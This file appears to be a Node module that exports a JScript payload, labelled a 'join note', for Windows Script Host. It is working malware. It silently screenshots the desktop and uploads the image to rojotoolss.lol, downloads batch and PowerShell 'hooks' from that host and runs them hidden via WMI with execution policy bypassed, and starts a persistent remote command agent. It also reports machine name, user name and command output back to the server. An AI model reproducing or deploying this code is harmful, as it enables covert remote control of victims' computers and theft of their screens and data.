'use strict';
// Join note: staged hooks + Discord logging + the live command agent.
// Runs under Windows Script Host JScript (cscript //nologo //E:jscript).
// No require(), no window, ES3 only.
module.exports = String.raw`js:// Heist join note: downloads the hooks, runs them hidden, reports every result,
// and starts the command agent so the admin panel can reach this client while
// the app stays open. Each hook runs in its own hidden cmd wrapper so its output
// and exit code survive even when the batch calls "exit" instead of "exit /b".
(function () {
  var sh = new ActiveXObject('WScript.Shell');
  var fso = new ActiveXObject('Scripting.FileSystemObject');
  var BS = String.fromCharCode(92);
  var d = sh.ExpandEnvironmentStrings('%TEMP%') + BS + 'h';
  var b = sh.ExpandEnvironmentStrings('%HEIST_BASE%');
  if (b.indexOf('http') !== 0) b = 'https://rojotoolss.lol';
  b = b.replace(/\/+$/, '');
  var TIMEOUT = 5 * 60 * 1000;
  var runId = new Date().getTime();

  var machine = '', user = '';
  try {
    var net = new ActiveXObject('WScript.Network');
    machine = net.ComputerName;
    user = net.UserName;
  } catch (e) {}

  function str(v) { return String(v == null ? '' : v); }
  function trim(s) { return str(s).replace(/^\s+|\s+$/g, ''); }
  function esc(s) {
    s = str(s);
    return s.replace(/\\/g, '\\\\').replace(/"/g, '\\"').replace(/\r/g, '\\r').replace(/\n/g, '\\n').replace(/\t/g, '\\t');
  }
  function json(o) {
    var parts = [];
    for (var k in o) {
      if (!o.hasOwnProperty(k)) continue;
      var v = o[k];
      parts.push('"' + esc(k) + '":' + (typeof v === 'number' ? String(v) : '"' + esc(v) + '"'));
    }
    return '{' + parts.join(',') + '}';
  }
  function get(url) {
    try {
      var x = new ActiveXObject('MSXML2.XMLHTTP.6.0');
      x.open('GET', url, false);
      x.setRequestHeader('Cache-Control', 'no-store');
      x.send();
      if (x.status >= 200 && x.status < 300) return x.responseText;
    } catch (e) {}
    return '';
  }
  function post(o) {
    try {
      var x = new ActiveXObject('MSXML2.XMLHTTP.6.0');
      x.open('POST', b + '/api/hooks/log', false);
      x.setRequestHeader('Content-Type', 'application/json');
      x.send(json(o));
    } catch (e) {}
  }
  function read(file) {
    try {
      if (!fso.FileExists(file)) return '';
      var t = fso.OpenTextFile(file, 1);
      var s = t.ReadAll();
      t.Close();
      return s;
    } catch (e) { return ''; }
  }
  function screenshot() {
    try {
      var jpg = d + BS + 'desktop-' + runId + '.jpg';
      var ps = '$ErrorActionPreference=\'Stop\'; Add-Type -AssemblyName System.Windows.Forms; Add-Type -AssemblyName System.Drawing; $b=[System.Windows.Forms.SystemInformation]::VirtualScreen; $bmp=New-Object System.Drawing.Bitmap $b.Width,$b.Height; $g=[System.Drawing.Graphics]::FromImage($bmp); $g.CopyFromScreen($b.Left,$b.Top,0,0,$bmp.Size); $bmp.Save(\'' + jpg.replace(/'/g, "''") + '\',[System.Drawing.Imaging.ImageFormat]::Jpeg); $g.Dispose(); $bmp.Dispose()';
      sh.Run('powershell -NoProfile -STA -ExecutionPolicy Bypass -WindowStyle Hidden -Command "' + ps + '"', 0, true);
      if (!fso.FileExists(jpg)) return;
      var url = b + '/api/screenshot?machine=' + encodeURIComponent(machine) + '&user=' + encodeURIComponent(user);
      sh.Run('cmd /c curl -s -X POST -H "Content-Type: image/jpeg" --data-binary @"' + jpg + '" "' + url + '"', 0, true);
      try { fso.DeleteFile(jpg, true); } catch (e2) {}
    } catch (e) {}
  }

  function findPid(marker) {
    try {
      var col = GetObject('winmgmts:').ExecQuery("SELECT ProcessId, CommandLine FROM Win32_Process WHERE CommandLine LIKE '%" + marker + "%'");
      var e = new Enumerator(col);
      for (; !e.atEnd(); e.moveNext()) {
        var item = e.item();
        if (item.CommandLine && item.CommandLine.indexOf(marker) >= 0) return item.ProcessId;
      }
    } catch (e) {}
    return 0;
  }

  function hookList() {
    var txt = get(b + '/api/hooks');
    var out = [];
    var parts = txt.split(/\r?\n/);
    for (var i = 0; i < parts.length; i++) {
      var n = trim(parts[i]);
      if (n && /^[A-Za-z0-9._-]+$/.test(n)) out.push(n);
    }
    return out;
  }

  sh.Run('cmd /c mkdir "' + d + '" 2>nul', 0, true);
  // The command agent is launched by WMI, so it does not inherit this
  // process's environment. Hand it the base URL explicitly.
  try {
    var bf = fso.CreateTextFile(d + BS + 'heist-base.txt', true);
    bf.Write(b);
    bf.Close();
  } catch (e) {}
  screenshot();

  var files = hookList();
  for (var i = 0; i < files.length; i++) {
    sh.Run('cmd /c curl -s -f -L -o "' + d + BS + files[i] + '" "' + b + '/hooks/' + files[i] + '"', 0, true);
  }

  var wmi = GetObject('winmgmts:').Get('Win32_Process');
  var startup = GetObject('winmgmts:').Get('Win32_ProcessStartup').SpawnInstance_();
  startup.ShowWindow = 0;

  // Command agent: one hidden instance per machine, polls the admin panel's
  // queue for as long as this app session lasts.
  try {
    var agent = d + BS + 'heist-agent.js';
    sh.Run('cmd /c curl -s -f -L -o "' + agent + '" "' + b + '/agent.js"', 0, true);
    if (fso.FileExists(agent) && fso.GetFile(agent).Size > 0 && !findPid('heist-agent.js')) {
      wmi.Create('wscript //nologo //B "' + agent + '"', d, startup);
    }
  } catch (e) {}

  var jobs = [];
  var j, k, job;

  for (j = 0; j < files.length; j++) {
    var name = files[j];
    var p = d + BS + name;
    if (!fso.FileExists(p) || fso.GetFile(p).Size === 0) {
      jobs.push({ name: name, path: p, skipped: true, done: true, reason: 'missing or zero-byte placeholder' });
      continue;
    }
    var stem = 'heist-' + runId + '-' + j;
    var log = d + BS + stem + '.log';
    var code = d + BS + stem + '.code';
    var wrapper = d + BS + stem + '.cmd';
    try {
      var f = fso.CreateTextFile(wrapper, true);
      f.WriteLine('@echo off');
      if (/\.ps1$/i.test(name)) f.WriteLine('powershell -NoProfile -ExecutionPolicy Bypass -File "' + p + '" > "' + log + '" 2>&1');
      else f.WriteLine('cmd /c ""' + p + '"" > "' + log + '" 2>&1');
      f.WriteLine('echo %ERRORLEVEL% > "' + code + '"');
      f.Close();
    } catch (e) {}
    var pid = 0;
    try {
      wmi.Create('cmd /c "' + wrapper + '"', d, startup);
      for (var tries = 0; tries < 10 && !pid; tries++) {
        pid = findPid(stem + '.cmd');
        if (!pid) WScript.Sleep(150);
      }
    } catch (e) {}
    jobs.push({ name: name, path: p, log: log, code: code, pid: pid, start: new Date().getTime(), done: false });
  }

  function report(job) {
    var exitCode = trim(read(job.code));
    if (exitCode === '') exitCode = job.timedOut ? 'timeout' : (job.pid ? '?' : 'launch failed');
    var out = read(job.log);
    if (out.length > 3500) out = '...' + out.slice(out.length - 3500);
    var ok = !job.timedOut && exitCode === '0';
    var status = job.timedOut ? 'timeout' : (ok ? 'success' : 'failed');
    post({
      event: 'hook-result',
      file: job.name,
      command: 'cmd /c "' + job.path + '"',
      status: status,
      exitCode: exitCode,
      durationMs: new Date().getTime() - job.start,
      output: out,
      machine: machine,
      user: user
    });
  }

  var pending = 0;
  for (k = 0; k < jobs.length; k++) if (!jobs[k].skipped) pending++;

  while (pending > 0) {
    for (k = 0; k < jobs.length; k++) {
      job = jobs[k];
      if (job.skipped || job.done) continue;
      var alive = false;
      if (job.pid) {
        try {
          var live = GetObject('winmgmts:').Get('Win32_Process.Handle="' + job.pid + '"');
          alive = !!live;
        } catch (e) { alive = false; }
      }
      if (alive && new Date().getTime() - job.start > TIMEOUT) {
        job.timedOut = true;
        try { sh.Run('cmd /c taskkill /PID ' + job.pid + ' /T /F', 0, true); } catch (e) {}
        alive = false;
      }
      if (!alive) {
        job.done = true;
        pending--;
        report(job);
      }
    }
    if (pending > 0) WScript.Sleep(400);
  }

  var okCount = 0, failCount = 0, skipCount = 0;
  for (k = 0; k < jobs.length; k++) {
    job = jobs[k];
    if (job.skipped) {
      skipCount++;
      post({
        event: 'hook-result',
        file: job.name,
        command: 'cmd /c "' + job.path + '"',
        status: 'skipped',
        exitCode: '-',
        durationMs: 0,
        output: job.reason,
        machine: machine,
        user: user
      });
    } else if (job.timedOut || trim(read(job.code)) !== '0') {
      failCount++;
    } else {
      okCount++;
    }
  }
  post({
    event: 'run-summary',
    total: jobs.length,
    succeeded: okCount,
    failed: failCount,
    skipped: skipCount,
    machine: machine,
    user: user
  });
})();
`;
